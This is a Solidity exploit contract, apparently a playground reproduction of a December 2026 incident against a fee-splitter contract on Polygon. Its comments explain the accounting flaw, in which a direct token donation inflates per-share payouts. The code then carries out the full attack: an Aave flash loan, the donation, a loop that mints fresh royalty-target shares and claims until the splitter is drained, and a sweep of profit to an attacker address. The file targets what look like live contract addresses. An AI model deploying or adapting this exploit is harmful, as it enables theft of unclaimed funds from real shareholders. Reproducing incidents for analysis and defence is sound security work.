// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-19 Nested Finance incident (Polygon).
// Same calls as the Foundry suite, with no cheats: an Aave V3 flash loan supplies
// all of the USDC.e working capital (the direct donation, one fee, and a small
// buffer), so the contract starts empty and the USDC.e left after the loan is
// repaid is the profit, swept to the attacker EOA.
//
// FeeSplitter.getAmountDue pays each account totalReceived * shares / totalShares,
// where totalReceived = totalReleased + USDC.balanceOf(FeeSplitter). Tokens sent
// straight to the contract raise totalReceived without minting any shares, so every
// existing share becomes worth more than the unit that bought it. The attacker
// donates 36 x totalShares directly, then repeatedly mints a fresh royalties target
// 1.5 x totalShares of shares and claims its (now inflated) pro-rata, taking back the
// donation plus the 11,871.45 USDC.e the real shareholders had not claimed yet.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IFeeSplitter {
    function totalShares(address token) external view returns (uint256);
    function sendFeesWithRoyalties(address royaltiesTarget, address token, uint256 amount) external;
    function releaseTokensNoETH(address[] calldata tokens) external;
}

interface IAavePool {
    function flashLoanSimple(
        address receiver,
        address asset,
        uint256 amount,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant USDC = IERC20(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174); // USDC.e
    IFeeSplitter constant SPLITTER = IFeeSplitter(0x449D088C9f184AF598fe72d26742A58A11c5200f);
    IAavePool constant AAVE = IAavePool(0x794a61358D6845594F94dc1DB02A252b5b4814aD);

    uint256 constant DONATION_MULTIPLE = 36; // direct transfer = 36 x totalShares
    uint256 constant LOAN_EXTRA = 10_000e6; // borrowed on top of the transfer and one fee
    uint256 constant STOP_BELOW = 1000e6; // stop once the FeeSplitter holds less than this

    function run() external payable {
        uint256 shares = SPLITTER.totalShares(address(USDC));
        uint256 donation = shares * DONATION_MULTIPLE;
        uint256 fee = shares * 15 / 10;
        USDC.approve(address(SPLITTER), type(uint256).max);
        AAVE.flashLoanSimple(address(this), address(USDC), donation + fee + LOAN_EXTRA, abi.encode(donation, fee), 0);
        uint256 profit = USDC.balanceOf(address(this));
        USDC.transfer(ATTACKER, profit);
    }

    function executeOperation(
        address,
        uint256 amount,
        uint256 premium,
        address,
        bytes calldata params
    ) external returns (bool) {
        require(msg.sender == address(AAVE), "not Aave");
        (uint256 donation, uint256 fee) = abi.decode(params, (uint256, uint256));

        // 1. Transfer USDC.e straight to the FeeSplitter: totalReceived grows, the share count does not.
        USDC.transfer(address(SPLITTER), donation);

        // 2. Each round a fresh account gets shares for the fee and claims its part of the inflated balance.
        while (USDC.balanceOf(address(SPLITTER)) >= STOP_BELOW) {
            RoyaltiesTarget target = new RoyaltiesTarget();
            SPLITTER.sendFeesWithRoyalties(address(target), address(USDC), fee);
            target.claim();
        }

        // 3. Aave pulls the loan and its premium back; the USDC.e left over is the profit.
        USDC.approve(address(AAVE), amount + premium);
        return true;
    }
}

contract RoyaltiesTarget {
    IERC20 constant USDC = IERC20(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174);
    IFeeSplitter constant SPLITTER = IFeeSplitter(0x449D088C9f184AF598fe72d26742A58A11c5200f);

    function claim() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(USDC);
        SPLITTER.releaseTokensNoETH(tokens);
        USDC.transfer(msg.sender, USDC.balanceOf(address(this)));
    }
}
